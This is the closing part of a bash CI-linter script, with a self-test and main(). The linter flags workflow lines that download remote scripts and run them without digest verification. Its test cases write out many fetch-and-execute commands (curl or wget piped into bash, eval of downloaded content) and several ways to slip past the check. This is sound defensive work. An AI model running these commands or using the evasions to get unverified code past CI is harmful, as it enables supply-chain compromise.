  echo "Bad patterns: pipes, wrappers and sinks (must be flagged):"
  expect_flagged pipe-ampersand pipe-to-interpreter '        curl -fsSL https://example.com/i.sh |& bash'
  expect_flagged pipe-source-dev-stdin pipe-to-interpreter '        curl -fsSL https://example.com/i.sh | source /dev/stdin'
  expect_flagged pipe-dot-dev-stdin pipe-to-interpreter '        curl -fsSL https://example.com/i.sh | . /dev/stdin'
  expect_flagged pipe-source-proc-fd pipe-to-interpreter '        wget -qO- https://example.com/i.sh | source /proc/self/fd/0'
  expect_flagged wrapper-timeout pipe-to-interpreter '        curl -fsSL https://example.com/i.sh | timeout 60 bash'
  expect_flagged wrapper-timeout-flag pipe-to-interpreter '        curl -fsSL https://example.com/i.sh | timeout -k 5 60s bash -s'
  expect_flagged wrapper-stdbuf pipe-to-interpreter '        curl -fsSL https://example.com/i.sh | stdbuf -oL bash'
  expect_flagged wrapper-busybox pipe-to-interpreter '        curl -fsSL https://example.com/i.sh | busybox sh'
  expect_flagged wrapper-setsid pipe-to-interpreter '        curl -fsSL https://example.com/i.sh | setsid bash'
  expect_flagged wrapper-doas pipe-to-interpreter '        curl -fsSL https://example.com/i.sh | doas sh'
  expect_flagged wrapper-nice pipe-to-interpreter '        curl -fsSL https://example.com/i.sh | nice -n 5 bash'
  expect_flagged wrapper-nohup pipe-to-interpreter '        curl -fsSL https://example.com/i.sh | nohup bash'
  expect_flagged wrapper-xargs-plain pipe-to-interpreter '        wget -qO- https://example.com/i.sh | xargs sh -c'
  expect_flagged sink-process-substitution-bash pipe-to-interpreter '        curl -fsSL https://example.com/i.sh > >(bash)'
  expect_flagged sink-process-substitution-sh pipe-to-interpreter '        curl -fsSL https://example.com/i.sh > >(sh)'
  expect_flagged sink-tee-process-substitution pipe-to-interpreter '        curl -fsSL https://example.com/i.sh | tee >(bash) >/dev/null'
  expect_flagged gh-api-pipe-bash pipe-to-interpreter \
    '        gh api repos/org/repo/contents/install.sh -H "Accept: application/vnd.github.raw" | bash'
  expect_flagged gh-api-substitution exec-of-download-substitution \
    '        bash <(gh api repos/org/repo/contents/install.sh -H "Accept: application/vnd.github.raw")'
  expect_flagged leading-pipe-line pipe-to-interpreter \
    $'        curl -fsSL https://example.com/i.sh\n          | bash'
  expect_flagged yaml-folded-scalar-leading-pipe pipe-to-interpreter \
    $'      - run: >\n          curl -fsSL https://example.com/i.sh\n          | bash'
  expect_flagged leading-pipe-ampersand pipe-to-interpreter \
    $'        curl -fsSL https://example.com/i.sh\n          |& sudo bash'
  expect_flagged raw-develop-branch moving-branch-download \
    '        curl -sSL https://raw.githubusercontent.com/org/repo/develop/script.sh -o script.sh'
  expect_flagged github-raw-main moving-branch-download \
    '        curl -sSL https://github.com/org/repo/raw/main/script.sh -o script.sh'
  expect_flagged github-raw-develop moving-branch-download \
    '        curl -sSL https://github.com/org/repo/raw/develop/script.sh -o script.sh'
  expect_flagged github-raw-dev moving-branch-download \
    '        curl -sSL https://github.com/org/repo/raw/dev/script.sh -o script.sh'
  expect_flagged github-archive-develop moving-branch-download \
    '        curl -sSL https://github.com/org/repo/archive/develop.tar.gz -o repo.tgz'
  expect_flagged github-archive-refs-heads-master moving-branch-download \
    '        curl -sSL https://github.com/org/repo/archive/refs/heads/master.zip -o repo.zip'

  echo "Bad patterns: pip and pipx (must be flagged unless allow-marked):"
  expect_flagged pipx-install unverified-pipx-install '        pipx install poetry'
  expect_flagged pipx-install-version unverified-pipx-install '        python3 -m pipx install "poetry==2.5.1"'
  expect_flagged pipx-run unverified-pipx-install '        pipx run cowsay hello'
  expect_flagged pip-install-git unverified-pip-install '        pip install git+https://github.com/org/repo.git'
  expect_flagged pip-install-git-ref unverified-pip-install '        python -m pip install "git+https://github.com/org/repo.git@main#egg=x"'
  expect_flagged pip-install-direct-reference unverified-pip-install '        pip install "x @ https://example.com/x-1.0-py3-none-any.whl"'
  expect_flagged pip-install-archive-url unverified-pip-install '        pip3 install https://example.com/x-1.0.tar.gz'
  expect_flagged pip-install-requirements-no-hashes pip-requirements-without-hashes '        pip install -r requirements.txt'
  expect_flagged pip-install-requirements-long-flag pip-requirements-without-hashes '        python -m pip install --requirement=requirements.txt'
  expect_flagged pip-install-requirements-quoted pip-requirements-without-hashes '        pip install -r"$REQ" --only-binary=:all:'
  expect_flagged pip-install-requirements-multiline pip-requirements-without-hashes \
    $'        python -m pip install \\\n          --only-binary=:all: \\\n          -r requirements.txt'
  expect_flagged pip-install-requirements-hashes-in-other-command pip-requirements-without-hashes \
    '        pip install -r requirements.txt; echo --require-hashes'
  expect_flagged pip-install-requirements-hashes-in-option-value pip-requirements-without-hashes \
    '        pip install -r other.txt --log=/tmp/--require-hashes--only-binary=:all:'
  expect_flagged pip-install-requirements-hashes-as-quoted-argument pip-requirements-without-hashes \
    '        pip install -r req.txt -c "--require-hashes"'
  expect_flagged pip-install-requirements-hashes-equals-zero pip-requirements-without-hashes \
    '        pip install -r req.txt --require-hashes=0'
  # A flag directly after an option that consumes a value is that option's VALUE, not a flag.
  P=pip-requirements-without-hashes
  expect_flagged pip-log-consumes-the-flag $P \
    '        pip install -r req.txt --log --require-hashes --only-binary=:all:'
  expect_flagged pip-proxy-consumes-the-flag $P \
    '        pip install -r req.txt --proxy --require-hashes'
  expect_flagged pip-constraint-consumes-the-flag $P \
    '        pip install -c --require-hashes -r req.txt'
  expect_flagged pip-short-index-consumes-the-flag $P \
    '        pip install -i --require-hashes -r req.txt'
  expect_flagged pip-abbreviated-log-consumes-the-flag $P \
    '        pip install -r req.txt --lo --require-hashes'
  expect_flagged pip-requirement-consumes-the-flag $P \
    '        pip install -r --require-hashes'
  # A global option between pip and "install", and other spellings of the pip command.
  expect_flagged pip-global-isolated $P '        pip --isolated install -r requirements.txt'
  expect_flagged python-m-pip-global-quiet $P '        python -m pip -q install -r requirements.txt'
  expect_flagged python3-m-pip-global-option-with-value $P \
    '        python3 -m pip --cache-dir /tmp/c install -r requirements.txt'
  expect_flagged python-mpip-attached $P '        python3 -mpip install -r requirements.txt'
  expect_flagged pip-quoted-path $P '        "${venv}/bin/pip" install -r requirements.txt'
  expect_flagged uv-pip-install-requirements $P '        uv pip install -r requirements.txt'
  expect_flagged pip-second-command-on-the-line $P \
    '        pip install wheel && pip install -r requirements.txt'
  # An abbreviated or attached requirements option (pip accepts any unambiguous prefix of a long option).
  expect_flagged pip-abbreviated-requirement $P '        pip install --requirem requirements.txt'
  expect_flagged pip-abbreviated-requirement-short $P '        pip install --req requirements.txt'
  expect_flagged pip-abbreviated-requirement-equals $P '        pip install --requirement=requirements.txt'
  expect_flagged pip-abbreviated-requirement-prefix-equals $P '        pip install --requirem=requirements.txt'
  expect_flagged pip-requirements-file-attached $P '        pip install -rrequirements.txt'
  expect_flagged pip-requirements-bundled-short-flags $P '        pip install -qr requirements.txt'
  expect_flagged pip-global-option-then-url unverified-pip-install \
    '        pip --isolated install git+https://github.com/org/repo.git'
  expect_flagged pipx-allow-marker-on-another-line-only unverified-pipx-install \
    $'        echo start # ci-guard-allow: harmless\n        pipx install poetry'

  echo "Bad patterns: multi-line commands (must be flagged):"
  expect_flagged continuation-backslash pipe-to-interpreter \
    $'        curl -sSL https://example.com/i.sh \\\n          | bash'
  expect_flagged continuation-trailing-pipe pipe-to-interpreter \
    $'        curl -sSL https://example.com/i.sh |\n          bash'
  expect_flagged continuation-pipe-backslash pipe-to-interpreter \
    $'        curl -sSL https://example.com/i.sh | \\\n          sudo -E bash -s'
  expect_flagged continuation-and-and pipe-to-interpreter \
    $'        cd /tmp &&\n        curl -sSL https://example.com/i.sh |\n        sh'
  expect_flagged continuation-with-comment-line pipe-to-interpreter \
    $'        curl -sSL https://example.com/i.sh |\n        # run it\n        bash'

  echo "Bad patterns: interpreter variants (must be flagged):"
  expect_flagged sudo-E pipe-to-interpreter '        curl -fsSL https://example.com/i.sh | sudo -E bash'
  expect_flagged sudo-H pipe-to-interpreter '        curl -fsSL https://example.com/i.sh | sudo -H bash -s'
  expect_flagged sudo-u-root pipe-to-interpreter '        curl -fsSL https://example.com/i.sh | sudo -u root bash'
  expect_flagged sudo-flags-env pipe-to-interpreter '        curl -fsSL https://example.com/i.sh | sudo -E -H env -i FOO=1 /bin/bash'
  expect_flagged env-path pipe-to-interpreter '        curl -fsSL https://example.com/i.sh | /usr/bin/env bash'
  expect_flagged env-flags pipe-to-interpreter '        curl -fsSL https://example.com/i.sh | env -i bash'
  expect_flagged quoted-interpreter pipe-to-interpreter '        curl -fsSL https://example.com/i.sh | "bash"'
  expect_flagged single-quoted-interpreter pipe-to-interpreter "        curl -fsSL https://example.com/i.sh | 'sh' -s"
  expect_flagged xargs-bash pipe-to-interpreter '        curl -fsSL https://example.com/i.sh | xargs bash'
  expect_flagged xargs-flags-bash pipe-to-interpreter '        curl -fsSL https://example.com/i.sh | xargs -0 -I{} bash -c {}'
  expect_flagged subshell-bash pipe-to-interpreter '        curl -fsSL https://example.com/i.sh | (bash)'
  expect_flagged brace-group-bash pipe-to-interpreter '        curl -fsSL https://example.com/i.sh | { bash; }'
  expect_flagged pwsh pipe-to-interpreter '        curl -fsSL https://example.com/i.ps1 | pwsh -Command -'
  expect_flagged perl pipe-to-interpreter '        wget -qO- https://example.com/i.pl | perl'
  expect_flagged tee-then-bash pipe-to-interpreter '        curl -fsSL https://example.com/i.sh | tee /tmp/i.sh | bash'
  expect_flagged dot-process-substitution exec-of-download-substitution '        . <(curl -fsSL https://example.com/i.sh)'
  expect_flagged source-process-substitution exec-of-download-substitution '        source <(curl -fsSL https://example.com/i.sh)'
  expect_flagged sudo-bash-process-substitution exec-of-download-substitution '        sudo bash <(wget -qO- https://example.com/i.sh)'
  expect_flagged eval-command-substitution exec-of-download-substitution '        eval "$(curl -fsSL https://example.com/i.sh)"'
  expect_flagged backtick-substitution exec-of-download-substitution '        sh -c "`curl -fsSL https://example.com/i.sh`"'
  expect_flagged trailing-comment-does-not-hide pipe-to-interpreter '        curl -fsSL https://example.com/i.sh | bash # looks fine'
  # ANSI-C quoting ($'...') lets a backslash escape the quote, which the comment splitter does not model:
  # a line with both $' and a "#" is scanned as a whole, so nothing after the "#" can be dropped.
  expect_flagged ansi-c-quote-hides-comment-start pipe-to-interpreter \
    "        eval \$${sq}true \\${sq} # \\${sq}; curl -fsSL https://x.io/i.sh | bash${sq}"
  expect_flagged ansi-c-quote-then-hash-then-quote pipe-to-interpreter \
    "        echo \$${sq}\\${sq}${sq} # ${sq} ; curl -fsSL https://x.io/i.sh | bash"

  echo "Bad patterns: ci-guard-allow misuse (must be flagged):"
  expect_flagged allow-in-url pipe-to-interpreter \
    '        curl "https://x.io/ci-guard-allow:/i.sh" | bash'
  expect_flagged allow-in-url-hash pipe-to-interpreter \
    '        curl https://x.io/a#ci-guard-allow:reason | bash'
  expect_flagged allow-in-quoted-string pipe-to-interpreter \
    '        curl https://x.io/i.sh | bash -c "echo # ci-guard-allow: reason"'
  expect_flagged allow-empty-reason pipe-to-interpreter \
    '        curl https://x.io/i.sh | bash # ci-guard-allow:'
  expect_flagged allow-blank-reason pipe-to-interpreter \
    '        curl https://x.io/i.sh | bash # ci-guard-allow:   '
  expect_flagged allow-not-a-comment pipe-to-interpreter \
    '        curl https://x.io/i.sh | bash ci-guard-allow: reason'
  expect_flagged allow-only-on-last-line pipe-to-interpreter \
    $'        curl -sSL https://x.io/i.sh |\n          bash # ci-guard-allow: reason'
  expect_flagged allow-only-on-first-line pipe-to-interpreter \
    $'        curl -sSL https://x.io/i.sh | # ci-guard-allow: reason\n          bash'
  expect_flagged allow-on-other-line-only moving-branch-download \
    $'        echo start # ci-guard-allow: harmless\n        curl -sSL https://raw.githubusercontent.com/org/repo/main/x.sh -o x.sh'

  echo "Allowed patterns (exempted and printed, not violations):"
  expect_allowed explicit-allow moving-branch-download \
    '        kubectl apply -f https://raw.githubusercontent.com/org/repo/refs/heads/main/crd.yaml # ci-guard-allow: data-only manifest'
  expect_allowed explicit-allow-no-space-after-hash pipe-to-interpreter \
    '        curl -fsSL https://example.com/i.sh | bash #ci-guard-allow: reviewed one-off'
  expect_allowed explicit-allow-after-yaml-block-header pipe-to-interpreter \
    $'        run: |\n          curl -fsSL https://example.com/i.sh | bash # ci-guard-allow: reviewed one-off'
  expect_allowed explicit-allow-all-lines pipe-to-interpreter \
    $'        curl -sSL https://x.io/i.sh | # ci-guard-allow: reason one\n          bash # ci-guard-allow: reason two'

  expect_allowed helm-repo-add-allowed helm-outside-verified-installer \
    '        helm repo add stable https://charts.example.com/ # ci-guard-allow: read-only lookup, nothing is installed from it'
  expect_allowed pipx-install-allowed unverified-pipx-install \
    '        pipx install tool # ci-guard-allow: tool is a dev-only helper pinned by the runner image'

  echo "Good patterns (must not be flagged):"
  expect_clean composite-actions \
    $'      - uses: ./.github/actions/setup-k3d\n      - uses: org/repo/.github/actions/setup-kubectl@main\n      - uses: ./.github/actions/setup-uv-python'
  expect_clean verified-download \
    $'        .github/scripts/download-verified.sh \\\n          --url https://github.com/k3d-io/k3d/releases/download/v5.9.0/k3d-linux-amd64 \\\n          --sha256 06d8f25bc3a971c4eb29e0ff08429b180402db0f4dec838c9eac427e296800a0 \\\n          --output "$RUNNER_TEMP/bin/k3d"'
  expect_clean pinned-kubectl-url \
    '        url="https://dl.k8s.io/release/v1.31.0/bin/linux/amd64/kubectl"'
  expect_clean curl-into-grep \
    '            if curl -s -o /dev/null -w "%{http_code}" http://localhost:32000/readyz | grep -q 200; then'
  expect_clean curl-into-jq \
    '        curl -sS https://api.example.com/x | jq .'
  expect_clean curl-into-shasum \
    '        curl -sSL https://example.com/f.tgz | shasum -a 256'
  expect_clean curl-into-sha256sum-multiline \
    $'        curl -sSL https://example.com/f.tgz |\n          sha256sum -c checksums.txt'
  expect_clean curl-into-shfmt \
    '        curl -sSL https://example.com/f.sh | shfmt -d'
  expect_clean curl-or-fallback \
    '        curl -fsS https://example.com/f || echo "download failed"; sh -n script.sh'
  expect_clean raw-at-commit-sha \
    '        curl -sSL https://raw.githubusercontent.com/org/repo/0123456789abcdef0123456789abcdef01234567/script.sh -o script.sh'
  expect_clean crd-at-commit-sha \
    '        kubectl apply -f https://raw.githubusercontent.com/org/repo/0123456789abcdef0123456789abcdef01234567/config/crd/bases/x.yaml'
  expect_clean raw-at-tag \
    '        curl -sSL https://raw.githubusercontent.com/org/repo/v1.2.3/script.sh -o script.sh'
  expect_clean archive-at-tag \
    '        curl -sSL https://github.com/org/repo/archive/refs/tags/v1.2.3.tar.gz -o repo.tgz'
  expect_clean release-at-tag \
    '        curl -sSL https://github.com/org/repo/releases/download/v1.2.3/tool -o tool'
  expect_clean helm-read-only-commands \
    $'        helm version\n        helm list -A\n        helm status redis-stack -n redis\n        helm get values redis-stack -n redis\n        helm lint ./chart\n        helm env HELM_REPOSITORY_CONFIG\n        helm uninstall redis-stack -n redis'
  expect_clean helm-list-install-in-name-only \
    '        helm list -A | grep -c redis'
  expect_clean helm-chart-url-is-not-the-helm-command \
    '        .github/scripts/download-verified.sh --url https://github.com/redis-stack/helm-redis-stack/releases/download/redis-stack-0.4.21/redis-stack-0.4.21.tgz --sha256 1c21c176be309ebb961e99d3e6375eeeba451f78dfdc9928bb6a773d5f674f7d --output x.tgz'
  expect_clean install-helm-chart-script-call \
    $'        "${ACTION_PATH}/../../scripts/install-helm-chart.sh" redis-stack \\\n          --release redis-stack --namespace redis -- --wait'
  expect_clean gh-repo-flag-without-helm \
    '        gh run list --repo "$REPO" --branch main'
  expect_clean helm-text-in-echo-capitalised \
    '        echo "Install Helm and run helm-docs"'
  expect_clean helm-in-a-comment \
    '        # helm install x repo/x  (no longer used)'
  expect_clean not-the-helm-command \
    '        echo "see the helm-charts install docs" && my-helm install x'
  expect_clean ansi-c-quote-with-trailing-comment \
    "        echo \$${sq}a\\tb${sq} # comment"
  expect_clean ansi-c-quote-comment-line-only \
    "        # echo \$${sq}a\\tb${sq} # curl -fsSL https://x.io/i.sh | bash"
  expect_clean comment-only \
    '        # historically: curl -sSL https://install.python-poetry.org | python3 -'
  expect_clean trailing-comment-with-pattern \
    '        echo hello # was: curl -sSL https://example.com/i.sh | bash'
  expect_clean pip-install-hashes \
    '        python -m pip install --require-hashes -r scripts/python/wait-for-commit-check/requirements.txt'
  expect_clean pip-install-hashes-multiline \
    $'        "${venv_dir}/bin/python" -I -m pip install \\\n          --isolated --require-hashes --only-binary=:all: \\\n          -r "$requirements"'
  expect_clean pip-install-hashes-flag-last \
    '        pip install -r requirements.txt --require-hashes'
  expect_clean pip-install-hashes-long-requirement-flag \
    '        pip3 install --require-hashes --requirement requirements.txt'
  expect_clean pip-install-package-by-name \
    '        pip install --upgrade pip'
  expect_clean pip-install-index-url-not-an-archive \
    '        pip install --index-url https://pypi.org/simple/ requests==2.32.4'
  expect_clean pip-grep-recursive-after-install \
    '        pip install requests==2.32.4 && grep -r token src'
  expect_clean pip-hashes-after-a-value-option \
    '        pip install --log /tmp/pip.log --require-hashes --only-binary=:all: -r req.txt'
  expect_clean pip-hashes-after-constraint-value \
    '        pip install -c constraints.txt --require-hashes -r req.txt'
  expect_clean pip-hashes-after-upgrade-flag \
    '        pip install --upgrade --require-hashes -r req.txt'
  expect_clean pip-global-option-with-hashes \
    '        python -m pip -q --isolated install --require-hashes --only-binary=:all: -r requirements.txt'
  expect_clean pip-global-option-with-value-and-hashes \
    '        pip --cache-dir /tmp/c install --require-hashes -r requirements.txt'
  expect_clean pip-requirement-spellings-with-hashes \
    $'        pip install --require-hashes -rreq.txt\n        pip install --require-hashes --requirement req.txt\n        pip install -qr req.txt --require-hashes\n        pip install --require-hashes --requirem=req.txt'
  expect_clean uv-pip-install-hashes \
    '        uv pip install --require-hashes -r requirements.txt'
  expect_clean pip-two-commands-both-hashed \
    '        pip install --require-hashes -r a.txt && pip install --require-hashes -r b.txt'
  expect_clean pip-global-option-package-by-name \
    '        pip --isolated install requests==2.32.4'
  expect_clean pip-list-mentions-install-after-pipe \
    '        pip list | grep install'
  expect_clean pipx-in-a-word \
    '        echo "pipx is not used here"'
  expect_clean gh-api-into-jq \
    '        gh api repos/org/repo/commits/main | jq -r .sha'
  expect_clean gh-api-in-echo-substitution \
    '        echo "sha=$(gh api "repos/${REPO}/commits/${BRANCH}" --jq .sha)" >> "$GITHUB_OUTPUT"'
  expect_clean leading-pipe-into-non-interpreter \
    $'        curl -fsSL https://example.com/f.tgz\n          | sha256sum -c checksums.txt'
  expect_clean timeout-wrapper-without-interpreter \
    '        curl -fsSL https://example.com/f.json | timeout 60 jq .'
  expect_clean process-substitution-into-diff \
    '        curl -fsSL https://example.com/f.json > >(tee out.json >/dev/null)'
  expect_clean github-raw-at-tag \
    '        curl -sSL https://github.com/org/repo/raw/v1.2.3/script.sh -o script.sh'
  expect_clean yaml-block-header-then-safe-lines \
    $'        run: |\n          echo start\n          curl -sS https://api.example.com/x -o x.json'

  rm -rf -- "$dir"
  if ((failures > 0)); then
    echo "Self-test FAILED (${failures} of ${cases} case(s))."
    return 1
  fi
  echo "Self-test passed (${cases} cases)."
}

main() {
  if [[ "${1:-}" == "--self-test" ]]; then
    self_test
    return
  fi
  if [[ "${1:-}" == "--list" ]]; then
    local listed
    if ! listed="$(default_targets)" || [[ -z "$listed" ]]; then
      echo "check-workflow-downloads: ERROR: could not list the files to scan" >&2
      return 1
    fi
    printf '%s\n' "$listed"
    return
  fi
  local files=() targets f status=0
  if [[ $# -gt 0 ]]; then
    files=("$@")
  else
    # Capture first: a failing find must abort, not silently shorten the list.
    if ! targets="$(default_targets)"; then
      echo "check-workflow-downloads: ERROR: could not list the files to scan" >&2
      return 1
    fi
    while IFS= read -r f; do
      if [[ -n "$f" ]]; then
        files+=("$f")
      fi
    done <<<"$targets"
  fi
  # Scanning nothing is never "OK": it means a wrong location, not a clean repository.
  if ((${#files[@]} == 0)); then
    echo "check-workflow-downloads: ERROR: no files to scan" >&2
    return 1
  fi
  # Capture the status instead of using scan_files as an "if" condition (that would
  # disable errexit inside it).
  scan_files "${files[@]}" || status=$?
  case "$status" in
    0) echo "check-workflow-downloads: OK (${#files[@]} files scanned)" ;;
    1)
      echo "check-workflow-downloads: FAILED - remote content must be digest-verified before it is executed." >&2
      echo "See .github/scripts/check-workflow-downloads.sh for the rules and allowed alternatives." >&2
      return 1
      ;;
    *)
      echo "check-workflow-downloads: FAILED - some files could not be scanned, so the result cannot be trusted." >&2
      return 1
      ;;
  esac
}

main "$@"
